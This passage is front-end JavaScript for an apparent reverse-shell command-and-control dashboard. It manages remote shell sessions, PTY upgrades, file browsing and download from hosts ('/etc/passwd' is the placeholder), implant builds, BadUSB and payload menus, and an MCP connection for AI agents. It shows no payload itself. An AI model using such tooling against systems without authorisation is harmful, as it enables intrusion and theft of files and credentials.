          ),
          el(
            "button",
            {
              class: "btn micro",
              disabled: () => !uploadPath(),
              onclick: () => {
                const input = document.createElement("input");
                input.type = "file";
                input.onchange = () => {
                  const file = input.files && input.files[0];
                  const p = uploadPath();
                  if (file && p) uploadFileToHost(h.id, file, p);
                };
                input.click();
              },
            },
            "Choose file"
          ),
          el(
            "label",
            { class: "field" },
            el("span", {}, "Download from host"),
            el("input", {
              type: "text",
              placeholder: "/etc/passwd",
              value: downloadPath,
              oninput: (e) => setDownloadPath(e.target.value),
            })
          ),
          el(
            "button",
            {
              class: "btn micro",
              disabled: () => !downloadPath(),
              onclick: () => downloadFileFromHost(h.id, downloadPath()),
            },
            "Download"
          )
        )
    ),
    when(
      () => transfers.length > 0,
      () =>
        el(
          "div",
          { class: "file-transfers" },
          ...transfers.map((t) =>
            el(
              "div",
              { class: "file-transfer-row" + (t.error ? " error" : t.done ? " done" : "") },
              el("span", { class: "file-name" }, t.name || t.path),
              el("span", { class: "file-status" },
                t.error ? `error: ${t.error}` :
                t.done ? "done" :
                t.total ? `${Math.round((t.progress / t.total) * 100)}%` :
                `${t.progress} bytes`
              )
            )
          )
        )
    )
  );
};

const FileManagerPanel = (h) => {
  const state = () => getFsEntries(h.id);
  const path = () => getFsPath(h.id);
  return el(
    "div",
    { class: "file-manager" },
    el("div", { class: "list-group-label" }, el("span", {}, "File manager")),
    when(
      () => !h.alive,
      () => el("div", { class: "empty" }, "Host is offline")
    ),
    when(
      () => h.alive,
      () =>
        el(
          "div",
          { class: "file-manager-body" },
          el(
            "div",
            { class: "file-manager-path" },
            el(
              "button",
              {
                class: "btn micro",
                onclick: () => fsUp(h.id),
                disabled: () => path() === "." || path() === "/",
              },
              "Up"
            ),
            el("span", {}, path)
          ),
          when(
            () => state().loading,
            () => el("div", { class: "empty" }, "Loading…")
          ),
          when(
            () => state().error,
            () => el("div", { class: "file-manager-error" }, state().error)
          ),
          when(
            () => !state().loading && state().entries.length === 0 && !state().error,
            () => el("div", { class: "empty" }, "Empty directory")
          ),
          el(
            "div",
            { class: "file-manager-list" },
            list(
              () => state().entries,
              (e) => e.name,
              (e) =>
                el(
                  "div",
                  {
                    class: "file-manager-row " + (e.is_dir ? "dir" : "file"),
                    onclick: () => {
                      if (e.is_dir) {
                        fsNavigate(h.id, e.name);
                      } else {
                        const sep = path().includes("\\") ? "\\" : "/";
                        const filePath = path() === "." ? e.name : path() + sep + e.name;
                        downloadFileFromHost(h.id, filePath);
                      }
                    },
                  },
                  el("span", { class: "file-manager-icon" }, e.is_dir ? "📁" : "📄"),
                  el("span", { class: "file-manager-name" }, e.name),
                  when(
                    () => !e.is_dir,
                    () => el("span", { class: "file-manager-size" }, formatBytes(e.size))
                  )
                )
            )
          ),
          el(
            "button",
            {
              class: "btn micro",
              onclick: () => fsList(h.id, path()),
            },
            "Refresh"
          )
        )
    )
  );
};

function formatBytes(n) {
  if (n === 0) return "0 B";
  const units = ["B", "KB", "MB", "GB", "TB"];
  const i = Math.floor(Math.log10(n) / 3);
  const unit = units[Math.min(i, units.length - 1)];
  const value = n / Math.pow(1024, i);
  return value.toFixed(value >= 100 ? 0 : 1) + " " + unit;
}

const kv = (k, v) =>
  el(
    "div",
    { class: "kv" },
    el("span", { class: "k" }, k),
    el("span", { class: "v" }, String(v))
  );

const CommandPalette = () =>
  when(
    () => app.paletteOpen,
    () => {
      const items = paletteItems();
      return el(
        "div",
        {
          class: "palette-overlay",
          onclick: (e) => {
            if (e.target.classList.contains("palette-overlay")) closePalette();
          },
        },
        el(
          "div",
          { class: "palette" },
          el(
            "div",
            { class: "palette-input-wrap" },
            el("input", {
              type: "text",
              class: "palette-input",
              placeholder: "Jump to host or session…",
              value: () => app.paletteQuery,
              oninput: (e) => {
                app.paletteQuery = e.target.value;
                app.paletteIndex = 0;
              },
              onkeydown: (e) => {
                if (e.key === "ArrowDown") {
                  e.preventDefault();
                  paletteMove(1);
                } else if (e.key === "ArrowUp") {
                  e.preventDefault();
                  paletteMove(-1);
                } else if (e.key === "Enter") {
                  e.preventDefault();
                  paletteRunSelected();
                } else if (e.key === "Escape") {
                  e.preventDefault();
                  closePalette();
                }
              },
              autofocus: true,
            })
          ),
          el(
            "div",
            { class: "palette-list" },
            when(
              () => items.length === 0,
              () => el("div", { class: "palette-empty" }, "No matches")
            ),
            list(
              () => items,
              (it) => it.kind + ":" + it.id,
              (it, i) =>
                el(
                  "div",
                  {
                    class: () =>
                      "palette-row " +
                      it.kind +
                      (it.dead ? " dead" : "") +
                      (i === app.paletteIndex ? " active" : ""),
                    onclick: () => {
                      it.action();
                      closePalette();
                    },
                  },
                  el("span", { class: "palette-kind" }, it.kind === "host" ? "»_" : "$"),
                  el(
                    "div",
                    { class: "palette-meta" },
                    el("div", { class: "palette-title" }, it.title),
                    el("div", { class: "palette-sub" }, it.sub)
                  )
                )
            )
          ),
          el(
            "div",
            { class: "palette-footer" },
            el("span", {}, "↑↓ navigate"),
            el("span", {}, "↵ open"),
            el("span", {}, "esc close")
          )
        )
      );
    }
  );

const HelpModal = () =>
  when(
    () => app.helpOpen,
    () =>
      ModalShell({
        title: "Keyboard shortcuts",
        onClose: closeHelp,
        children: [
          el(
            "div",
            { class: "shortcut-grid" },
            el("div", { class: "shortcut-key" }, "?"),
            el("div", { class: "shortcut-desc" }, "Show this help"),
            el("div", { class: "shortcut-key" }, "Ctrl / Cmd + K"),
            el("div", { class: "shortcut-desc" }, "Open command palette"),
            el("div", { class: "shortcut-key" }, "↑ / ↓"),
            el("div", { class: "shortcut-desc" }, "Navigate palette / lists"),
            el("div", { class: "shortcut-key" }, "Enter"),
            el("div", { class: "shortcut-desc" }, "Open selected item"),
            el("div", { class: "shortcut-key" }, "Esc"),
            el("div", { class: "shortcut-desc" }, "Close palette, help, or overlay"),
            el("div", { class: "shortcut-key" }, "Drag sidebar edge"),
            el("div", { class: "shortcut-desc" }, "Resize sidebar"),
            el("div", { class: "shortcut-key" }, "Drag log panel edge"),
            el("div", { class: "shortcut-desc" }, "Resize event log"),
            el("div", { class: "list-group-label shortcut-section" }, el("span", {}, "JavaScript shell (js>)")),
            el("div", { class: "shortcut-key" }, "Enter"),
            el("div", { class: "shortcut-desc" }, "Evaluate code (supports top-level await)"),
            el("div", { class: "shortcut-key" }, "↑ / ↓"),
            el("div", { class: "shortcut-desc" }, "Browse input history"),
            el("div", { class: "shortcut-key" }, "/reset"),
            el("div", { class: "shortcut-desc" }, "Clear pending multi-line input and reset VM context"),
            el("div", { class: "shortcut-key" }, "Ctrl + C"),
            el("div", { class: "shortcut-desc" }, "Cancel current input / multi-line block"),
            el("div", { class: "shortcut-key" }, "Ctrl + D"),
            el("div", { class: "shortcut-desc" }, "Delete char, or close channel on empty line")
          ),
        ],
      })
  );

const LogPanel = () =>
  el(
    "div",
    { class: "log-panel" },
    el("div", {
      class: "log-resizer",
      onmousedown: (e) => {
        e.preventDefault();
        startLogDrag(e);
      },
    }),
    el(
      "div",
      { class: "list-group-label" },
      el("span", {}, "Event log"),
      el("span", {}, () => `${app.logEntries.length}`)
    ),
    el(
      "div",
      { class: "log-entries" },
      when(
        () => app.logEntries.length === 0,
        () => el("div", { class: "empty" }, "No events")
      ),
      list(
        () => app.logEntries.slice(-50).reverse(),
        (e) => `${e.ts}:${e.level}:${e.message}`,
        (e) =>
          el(
            "div",
            { class: "log-entry " + e.level, title: JSON.stringify(e) },
            el("span", { class: "log-ts" }, formatTime(e.ts)),
            el("span", { class: "log-level" }, e.level),
            el("span", { class: "log-msg" }, e.message)
          )
      )
    )
  );

const Sidebar = () =>
  el(
    "aside",
    {
      class: () => "sidebar " + (app.sidebarOpen ? "open" : ""),
    },
    Brand(),
    el(
      "div",
      { class: "search-wrap" },
      el("input", {
        type: "text",
        class: "search",
        placeholder: "Filter hosts / sessions…",
        value: () => app.search,
        oninput: (e) => (app.search = e.target.value),
      })
    ),
    el(
      "div",
      { class: "session-list" },
      el(
        "div",
        { class: "list-group-label" },
        el("span", {}, "Hosts"),
        el("span", {}, () => `${liveHosts().length}`)
      ),
      list(liveHosts, (h) => h.id, hostRow),
      when(
        () => liveHosts().length === 0,
        () => el("div", { class: "empty" }, "No mux hosts")
      ),
      el(
        "div",
        { class: "list-group-label" },
        el("span", {}, "Active"),
        el("span", {}, () => `${liveSessions().length}`)
      ),
      list(liveSessions, (s) => s.id, sessionRow),
      when(
        () => liveSessions().length === 0,
        () => el("div", { class: "empty" }, "No active sessions")
      ),
      el(
        "div",
        { class: "list-group-label" },
        el("span", {}, "Offline"),
        el("span", {}, () => `${deadSessions().length}`),
        when(
          () => deadSessions().length > 0,
          () =>
            el(
              "button",
              {
                class: "btn micro clear-dead",
                onclick: clearDeadSessions,
                title: "Remove all offline sessions",
              },
              "Clear"
            )
        )
      ),
      list(deadSessions, (s) => s.id, sessionRow),
      when(
        () => deadSessions().length === 0,
        () => el("div", { class: "empty" }, "None")
      )
    ),
    LogPanel(),
    el(
      "div",
      { class: "sidebar-actions" },
      el(
        "button",
        {
          class: "btn",
          onclick: () => openModal("build"),
        },
        "Build"
      ),
      el(
        "button",
        {
          class: "btn js-btn",
          onclick: () => openModal("js"),
        },
        "Build JS"
      ),
      el(
        "button",
        {
          class: "btn",
          onclick: () => openModal("badusb"),
        },
        "BadUSB"
      ),
      el(
        "button",
        {
          class: "btn",
          onclick: openPayloads,
        },
        "Payloads"
      ),
      el(
        "button",
        {
          class: "btn",
          onclick: () => openModal("mcp"),
          title: "MCP server connection guide",
        },
        "MCP"
      )
    ),
    el("div", {
      class: "sidebar-resizer",
      onmousedown: (e) => {
        e.preventDefault();
        startSidebarDrag(e);
      },
    })
  );

const Hamburger = () =>
  el(
    "button",
    {
      class: "hamburger",
      onclick: () => (app.sidebarOpen = !app.sidebarOpen),
      "aria-label": "Toggle sessions",
      title: "Sessions",
    },
    el("span", {}),
    el("span", {}),
    el("span", {})
  );

const ToolbarActions = ({ isDropdown = false, onAction, className }) => {
  const wrap = (fn) => () => {
    fn();
    if (onAction) onAction();
  };
  return el(
    "div",
    { class: className || (isDropdown ? "toolbar-dropdown-menu" : "toolbar-actions") },
    el(
      "button",
      {
        class: "btn",
        disabled: () => !current(),
        onclick: wrap(() => {
          const c = current();
          if (c) downloadScrollback(c.id);
        }),
        title: "Download session scrollback",
      },
      "Download"
    ),
    el(
      "button",
      {
        class: "btn",
        disabled: () =>
          !current() ||
          !current().alive ||
          current().kind === "js" ||
          current().transport === "webshell" ||
          current().transport === "mux" ||
          current().upgraded,
        onclick: wrap(upgradeCurrent),
        title: "Upgrade the remote shell to a PTY-backed bash",
      },
      "Upgrade PTY"
    ),
    el(
      "button",
      {
        class: "btn danger",
        disabled: () => !current() || !current().alive,
        onclick: wrap(killCurrent),
      },
      "Kill"
    )
  );
};

const Toolbar = () =>
  el(
    "header",
    { class: "toolbar" },
    Hamburger(),
    el(
      "div",
      { class: "title" },
      el("span", { class: "remote-title" }, () =>
        current() ? `${current().remote}` : "No session selected"
      ),
      when(
        () => current(),
        () =>
          el(
            "span",
            { class: () => "badge " + (current() ? current().transport : "") },
            () => (current() ? current().transport : "")
          )
      ),
      when(
        () => current() && current().kind === "js",
        () => el("span", { class: "badge js" }, "JavaScript")
      ),
      when(
        () => current() && current().upgraded && current().transport !== "mux",
        () => el("span", { class: "badge tls" }, "PTY")
      )
    ),
    el("div", { class: "spacer" }),
    el(
      "div",
      {
        class: () =>
          "status " +
          (!current()
            ? ""
            : !current().alive
              ? "dead"
              : app.connected
                ? "connected"
                : "connecting"),
        title: () =>
          !current()
            ? "idle"
            : !current().alive
              ? "dead"
              : app.connected
                ? "connected"
                : "connecting…",
      },
      el("span", { class: "dot" })
    ),
    ToolbarActions({ class: "toolbar-desktop-actions" }),
    el(
      "div",
      { class: "toolbar-mobile-actions" },
      el(
        "button",
        {
          class: "btn",
          disabled: () => !current(),
          onclick: (e) => {
            e.stopPropagation();
            app.sessionMenuOpen = !app.sessionMenuOpen;
          },
        },
        () => (app.sessionMenuOpen ? "Session ▲" : "Session ▼")
      ),
      when(
        () => app.sessionMenuOpen,
        () => ToolbarActions({ isDropdown: true, onAction: closeSessionMenu })
      )
    )
  );

const Main = () =>
  el(
    "main",
    { class: "main" },
    Toolbar(),
    el(
      "div",
      { class: "content-area" },
      el(
        "div",
        { class: "term-wrap", style: () => (app.currentId ? "" : "display:none") },
        el("div", { id: "term-host", class: "term-host" })
      ),
      el(
        "div",
        { class: "placeholder", style: () => (app.currentId ? "display:none" : "") },
        el("div", {}, el("div", { class: "big" }, "Reverse Shell Listener"),
          el("div", {}, "Select a session to attach a terminal"))
      )
    )
  );

const SidebarBackdrop = () =>
  el(
    "div",
    {
      class: () => "sidebar-backdrop " + (app.sidebarOpen ? "open" : ""),
      onclick: () => (app.sidebarOpen = false),
    },
    ""
  );

// --- Resizable panels -------------------------------------------------------
const SIDEBAR_MIN = 200;
const SIDEBAR_MAX_PCT = 0.5; // 50vw
const LOG_PANEL_MIN = 120;
const LOG_PANEL_MAX_PCT = 0.6; // 60vh

function setSidebarWidth(px) {
  const max = Math.floor(window.innerWidth * SIDEBAR_MAX_PCT);
  const clamped = Math.max(SIDEBAR_MIN, Math.min(max, px));
  document.documentElement.style.setProperty("--sidebar-width", `${clamped}px`);
  app.sidebarWidth = clamped;
  localStorage.setItem("rsl.sidebarWidth", String(clamped));
}

function setLogHeight(px) {
  const max = Math.floor(window.innerHeight * LOG_PANEL_MAX_PCT);
  const clamped = Math.max(LOG_PANEL_MIN, Math.min(max, px));
  document.documentElement.style.setProperty("--log-height", `${clamped}px`);
  app.logHeight = clamped;
  localStorage.setItem("rsl.logHeight", String(clamped));
}

function initResizablePanels() {
  const savedWidth = localStorage.getItem("rsl.sidebarWidth");
  const savedHeight = localStorage.getItem("rsl.logHeight");
  if (savedWidth) setSidebarWidth(parseInt(savedWidth, 10));
  if (savedHeight) setLogHeight(parseInt(savedHeight, 10));
}

function startSidebarDrag(e) {
  const startX = e.clientX;
  const startWidth = app.sidebarWidth || 288;
  const handle = e.target;
  handle.classList.add("dragging");

  function onMove(ev) {
    const delta = ev.clientX - startX;
    setSidebarWidth(startWidth + delta);
  }

  function onUp() {
    handle.classList.remove("dragging");
    document.removeEventListener("mousemove", onMove);
    document.removeEventListener("mouseup", onUp);
  }

  document.addEventListener("mousemove", onMove);
  document.addEventListener("mouseup", onUp);
}

function startLogDrag(e) {
  const startY = e.clientY;
  const startHeight = app.logHeight || 220;
  const handle = e.target;
  handle.classList.add("dragging");
  // Log panel is at the bottom of the sidebar; dragging up grows the panel.
  function onMove(ev) {
    const delta = startY - ev.clientY;
    setLogHeight(startHeight + delta);
  }

  function onUp() {
    handle.classList.remove("dragging");
    document.removeEventListener("mousemove", onMove);
    document.removeEventListener("mouseup", onUp);
  }

  document.addEventListener("mousemove", onMove);
  document.addEventListener("mouseup", onUp);
}

// --- Boot ------------------------------------------------------------------
mount(document.getElementById("app"), () =>
  el("div", { class: "app" }, Sidebar(), SidebarBackdrop(), Main(), HostDetails(), CommandPalette(), HelpModal(), BuildModal(), BadUsbModal(), PayloadsModal(), McpModal())
);

connectSessionsStream();
connectLogStream();
loadBuildTargets();
loadServerConfig();
initResizablePanels();
loadCsrfToken().then(requestNotificationPermission);
